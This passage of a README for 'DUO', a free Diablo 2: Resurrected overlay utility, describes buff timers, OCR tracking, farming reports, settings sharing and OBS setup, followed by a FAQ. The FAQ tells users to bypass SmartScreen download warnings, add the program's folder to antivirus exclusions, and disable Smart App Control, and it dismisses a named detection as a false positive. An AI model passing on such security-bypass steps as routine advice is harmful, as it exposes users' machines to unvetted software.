* **⚡ 61 Built-In HD Icons & 1-Click Presets:** Covers all 8 classes plus universal buffs (CTA Battle Command/Orders, Enchant), alongside custom screen-region capture.
* **⌨️ Dual Hotkeys, Mouse Wheel & Gamepad Support:** Bind primary and secondary hotkeys per skill using keyboard, mouse buttons/wheel, or native gamepad buttons (incl. `LT` combos).
* **🎯 Multi-Client Target Window & Exclusive Groups:** Restrict triggers to a specific D2R window when multi-boxing, and group mutually exclusive buffs (`G1`–`G5`) so activating one cancels others in the same group.
* **🚨 Center Countdown & Smart Reset:** Flashes critical buffs in the center of your screen before expiry, auto-resets on game enter/exit, and ignores menu-closing keys.

### <a id="feature-ammo-en"></a>6. 🏹 Low Ammo / Arrow Alert
Alerts you visually and audibly when arrows or bolts drop below your chosen threshold during bow/crossbow play. *(Win11 Only · Requires D2R `Show Ammo on Skills` enabled)*

* **🎯 Accurate Skill Icon Matching:** Captures your primary bow/crossbow skill icon and reads only the ammo counter without false alerts on weapon swaps or in town.
* **🔔 3 Alert Modes & Custom Thresholds:** Customize threshold (default `100`), check/repeat intervals, and toggle Popup, Center Warning Card, or custom Sound alerts.

### <a id="feature-tracker-en"></a>7. 🗺️ Region, Monster & Worldstone Tracking
Tracks hunting area stay times, dangerous monster modifiers, Terror Zone Heralds, and Worldstone Act progress.

* **🗣️ Stay-Time Stats & TTS Voice Alerts:** Announces previous area clear times via popup and TTS audio upon transition, and shows exit mini guide maps for fixed-layout zones. *(Supports per-client Target Window selection in Multi-Client setups)*
* **👁️ Monster Attribute & 👑 Herald Counter (Win11 Only):** Scans configured monster modifiers across all classes and tracks Terror Zone Herald encounters (Stages 1–5) with a compact banner and session counter.
* **💎 Worldstone Terror Zone Mini HUD (Win11 Only):** Detects active Worldstone Acts from the minimap, tracks completion (Final Boss or TZ Favorites), and gives TTS reminders if leaving unvisited Acts behind.

### <a id="feature-report-en"></a>8. 📊 Daily Farming Report & Live Mini HUD
Keep track of your session pace and share polished daily/weekly farming summaries.

* **⏱️ Live Session Farming Mini HUD:** Consolidates multi-level dungeons into parent areas to show your Top 2 zones (runs, avg time, live timer), Herald counter, and `[S+]`/`[S]`/`[A]` drops & High Runes on screen.
* **📈 Daily Farming Report Card:** Aggregates Today / 3-Day / 7-Day pure hunt time, total runs, Top 7 areas, and loot roll quality/tier badges into a high-resolution card with 1-click clipboard copy and PNG export.

### <a id="feature-planner-en"></a>9. 🏃 Run Planner & In-Game Progress HUD
Set target run counts by area, Act, or Herald and monitor completion right on your screen.

* **🎯 Custom Targets & Sub-Dungeon Consolidation:** Filter/search areas across Acts 1–5 and consolidate multi-level dungeons into unified runs that accumulate pure hunting time until you exit the game.
* **🖥️ Focus View ↔ Full List View:** Shows a compact progress gauge (%, last/avg lap, +/- delta) for your current zone and expands to the full target list via hotkey.

### <a id="feature-timer-en"></a>10. ⏱️ Speedrun Timer
Benchmark gear upgrades and build tweaks with automatic run timing.

* **🔄 Game Auto-Sync & Pause in Town:** Automatically starts on game entry, pauses while in town (optional), and saves lap times on exit.
* **📊 Run-over-Run Comparison:** Displays +/- delta vs. your previous run alongside run count, average, and best record in a compact fixed UI.

### <a id="feature-snapshot-en"></a>11. 📷 Gear & Skill Build Snapshot Manager
Capture your character setup slot-by-slot and combine everything into a single shareable build image.

* **🛡️ Auto & Drag Slot Capture:** Capture 12 gear slots, 3 mercenary slots, custom charms, stats, and skill trees using `Space`-triggered tooltip auto-capture or manual drag.
* **🖼️ 1-Click Composite & Dictionary Lookup:** Merge gear/charms or your entire build into one card for instant clipboard sharing (`Ctrl` + `V`), or click `🔍` on any captured item to check Traderie prices.

### <a id="feature-relay-en"></a>12. 📋 Relay Game Name Capture & Copy
Quickly copy sequential game names during Baal, Chaos, or Cow relay runs. *(Win11 Only)*

* **⚡ 1-Click OCR & Auto `+1` Increment:** Press `Shift` + `C` to copy the room name to clipboard—with an optional **`+1` trailing number increment** (`baal-09` ➔ `baal-10`) for effortless lobby pasting.
* **🎯 Custom Region & Hotkey:** Calibrate the top-right capture box by mouse drag or pixel coordinates with live preview.

### <a id="feature-share-en"></a>13. 🔗 Settings Sharing, Backup & Reset
Export and import layouts, hotkeys, buff profiles, and Run Planner targets via WeakAuras-style share codes or `.duo` files.

* **📤 Modular Export & Zero-Leak Privacy:** Pick any of 17 setting categories to share; your personal **API Key (Token)**, game window targets, favorites, and drop history are strictly excluded.
* **📥 Diff Preview & Smart Resolution Scaling:** Preview incoming changes before applying and automatically scale overlay coordinates to match your monitor resolution/aspect ratio.
* **⏪ Automatic Pre-Backup & 1-Click Undo:** Automatically archives up to 20 backups before imports or resets so you can revert safely anytime.

### <a id="feature-obs-en"></a>14. 📺 OBS Studio Streaming & UI Convenience
Stream cleanly with a dedicated overlay canvas and smooth in-game ergonomics.

* **🎥 Dedicated OBS Window Capture (`DUO - Stream Overlay`):**
  * **Windows 11 Standard Mode:** Enable **`OBS Stream Capture`** in Settings ➔ add OBS **[Window Capture]** for `[DUO.exe]: DUO - Stream Overlay` with Capture Method **`Windows 10 (1903 and up)`** for filter-free transparency.
  * **Windows 10 Compat Mode:** Check **`↳ Win10 Compat Mode (BitBlt + Color Key)`** ➔ use **`BitBlt (Windows 7 and up)`** in OBS and apply a **`Magenta`** **[Color Key]** filter.
* **🛡️ Built-In QoL:** Click-through overlays, 1-click administrator relaunch helper, automatic hotkey blocking while chatting (`Enter`), item-display reminder, drag layout, and 1-click auto-update.

[⬆️ Back to Top / 한국어](#korean)

---

## <a id="custom-tips-en"></a>💡 Custom Tips
* **Open Install Folder:** Right-click the DUO tray icon ➔ **`📂 Open Install Folder`** for quick access.
* **Custom Fonts & Sounds:** Drop font files into `fonts/` or `.wav`/`.mp3` files into `sounds/` to select them in Settings.
* **Backup & Sharing:** Use **`[🔗 Settings Share, Backup & Reset]`** in Settings, or copy the `profiles/` and `builds/` folders directly.

---

## <a id="files-en"></a>📂 File & Folder Descriptions

Key user files and directories inside `%LocalAppData%\Programs\D2R Utility Overlay`. *(Do not delete bundled `.json` data files required by the app.)*

| File / Folder | Description |
| :--- | :--- |
| `DUO.exe` | Main executable file |
| `d2r_overlay_config.json` | Saved user preferences |
| `d2r_stats.db` | Local SQLite database for region stats and item drop history |
| `data/config_backups/` | Automatic and manual setting backup archives (up to 20 rotated) |
| `profiles/` | Custom buff profiles and captured skill icons |
| `builds/` | Build snapshot images and gear/skill setup data |
| `sounds/` | Custom `.mp3` / `.wav` alert sounds |
| `fonts/` | Custom user fonts |
| `log/` | Operational logs (`.log`) and debug captures |

> **📝 Log Files:** Right-click the tray icon ➔ **`📁 Open Log Folder`** to access `log/`. Attaching `app_debug.log` or `ocr_debug.log` when reporting issues helps diagnose problems quickly.

> **⚖️ Third-Party Notices & Licenses**
> * This program dynamically links **PySide6**, licensed under LGPLv3.
> * On-screen text recognition (OCR) features interface with the Windows 11 Snipping Tool OCR engine.

---

## <a id="environment-en"></a>💻 Tested Environment & FAQ

* **OS:** Windows 11 Pro 26H2 (64-bit)
* **Display:** 2560x1440 (QHD)
* **Game:** Diablo 2: Resurrected *(Fullscreen Mode recommended)*

### <a id="edge-download-en"></a>1. 🌐 Microsoft Edge Download Warning
If Edge or SmartScreen flags the download as "not commonly downloaded," it is simply because the release has not yet built up download volume.
1. Open Edge Downloads (`Ctrl` + `J`).
2. Click **`...`** next to the file ➔ **[Keep]**.
3. Click **[Show more]** ➔ **[Keep anyway]** to complete the download.

---

### <a id="oled-hdr-en"></a>2. 🖥️ OLED / HDR Tooltip OCR Issues
On OLED/HDR displays, Windows screen capture can render item tooltip backgrounds too transparent for reliable OCR.
* Try enabling **D2R Settings ➔ Gameplay ➔ Accessibility ➔ Large Font Mode** to darken tooltip backgrounds and improve text contrast.

---

### <a id="ocr-trouble-en"></a>3. ✂️ OCR Recognition Not Working
All OCR features (Item Auto-OCR, Shift Compare, Relay Game Name, Monster/Worldstone detection) rely on the **Windows 11 Snipping Tool (Snip & Sketch)** OCR engine.

Even on a fresh Windows 11 install, an older bundled Snipping Tool lacking OCR may be installed without showing an Update button in Microsoft Store. **Uninstall and reinstall** to fix it:
1. **Uninstall:** Right-click **Start** ➔ **[Installed apps]** ➔ find **Snipping Tool** (or **Snip & Sketch**) ➔ **`...` ➔ [Uninstall]**.
2. **Reinstall:** Reinstall the latest version from **Microsoft Store** or via the [Microsoft Snipping Tool reinstall guide](https://support.microsoft.com/en-us/windows/uninstall-and-reinstall-paint-and-snipping-tool-d21261f8-1c3a-4776-9262-2d34928b1962).
3. **Verify:** Relaunch DUO and test OCR recognition.

*(Reference: Running `(Get-AppxPackage -Name Microsoft.ScreenSketch).InstallLocation` in PowerShell shows `10.xxx` if an outdated Windows 10 package remains.)*

---

### <a id="monster-ocr-en"></a>4. 👾 Monster Attribute Detection Issues
1. **Update Snipping Tool:** Follow [FAQ #3](#ocr-trouble-en) first if OCR fails altogether.
2. **Verify Detection Area:** In **`Ctrl` + `Shift` + `S` ➔ [👾 Monster OCR]`**, use **`🎯 Select New Area with Mouse`** to align with the top-center monster name/attribute banner.
3. **Avoid UI Overlap:** Set **`Screen Capture Method`** to **`Capture Diablo Window Only`** so overlays like Terror Zone banners do not interfere with OCR.
4. **Check Filter Conditions:** Attributes prefixed with `*` are strictly required; lower **Min. Optional Attributes** if alerts never fire. Herald-only mode runs exclusively inside active Terror Zones.

---

### <a id="multiloader-en"></a>5. 👥 Multi-Loader Admin Privileges & Multi-Client Setup
* **Matching Admin Privileges:** When D2R runs as administrator via multi-loader, DUO must also run as administrator. Click **`[Restart as Administrator]`** on DUO's automatic prompt to elevate in one click. *(Avoid permanently checking 'Run as administrator' in File Properties so Windows Startup auto-run still works.)*
* **Multi-Client Target Window:** Assign **[Target Window]** in both individual buff settings and **[📍 Area Settings]** to your main client so secondary accounts never reset your main character's timers or skew stats.
* **Disappearing Title Bar (`Ctrl` + `T` Conflict):** Some multi-loaders bind `Ctrl` + `T` to hide the window title bar. Press `Ctrl` + `T` again to restore it, and rebind DUO's tooltip scan hotkey at the bottom-right of Item Search (`Ctrl` + `F`) to avoid conflicts.

---

### <a id="antivirus-en"></a>6. 🛡️ Antivirus False Positives
Because DUO listens for global hotkeys, some antivirus engines may trigger false positives (e.g., `Program:Win32/Contebrew.A!ml`). Every release installer is verified on the [VirusTotal Scan Report](https://www.virustotal.com/gui/file/d5290c41104092fff538bd566a402d8f83dc15fa4cb610c51ecc824d76864267).
1. Add `%LocalAppData%\Programs\D2R Utility Overlay` to your antivirus **exclusion list**.
2. Keep the default `AppData\Local` installation path.
3. On Windows 11, **Smart App Control** may need to be turned off if it blocks execution.

---

### <a id="startup-trouble-en"></a>7. 🚀 Windows Startup Auto-Run Not Working
1. **Uncheck "Run as administrator" (Most Common):** In `DUO.exe` **Properties ➔ Compatibility**, uncheck **`[Run this program as an administrator]`** and re-enable startup auto-run in DUO Settings. *(DUO will prompt for 1-click elevation whenever an admin D2R window is detected.)*
2. **Always Launch as Admin at Boot:** Create a task in **Windows Task Scheduler** with **`Run with highest privileges`**, trigger **`At log on`**, and action starting `DUO.exe`.
3. **Check Task Manager:** Press `Ctrl + Shift + Esc` ➔ **[Startup apps]** and ensure **DUO** is **Enabled**.

---

## <a id="support-en"></a>☕ Contact & Support

### 💡 Bug Reports & Feature Requests
* **GitHub Issues (Recommended):** [Open an Issue](https://github.com/ggeonu-abi/D2RUO/issues)
* **Email:** `miabohoja1@gmail.com`

### ☕ Support
**DUO is 100% free for everyone.** If it makes your Sanctuary runs smoother, buying a coffee helps support ongoing updates!

<a href='https://ko-fi.com/mrtunnelvision' target='_blank' rel='noopener noreferrer'><img height='36' style='border:0px;height:36px;' src='https://storage.ko-fi.com/cdn/kofi2.png?v=3' border='0' alt='Buy Me a Coffee at ko-fi.com' /></a>

---

<div style="display: flex; align-items: center; flex-wrap: wrap;">
  <span style="margin-right: 6px;"><a href="https://d2rduo.com/en/">DUO (D2RUO)</a> © 2026 by Vellen is licensed under <a href="https://creativecommons.org/licenses/by-nc-nd/4.0/">CC BY-NC-ND 4.0</a></span>
  <div style="display:flex; align-items:center; gap:2px; line-height:0;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/cc.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/by.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/nc.svg" alt="" style="height: 1.2em; margin:0; display:block;">
   <img src="https://mirrors.creativecommons.org/presskit/icons/nd.svg" alt="" style="height: 1.2em; margin:0; display:block;">
  </div>
</div>

**Credits:** Data provided by [D2TZ.info](https://www.d2tz.info/)
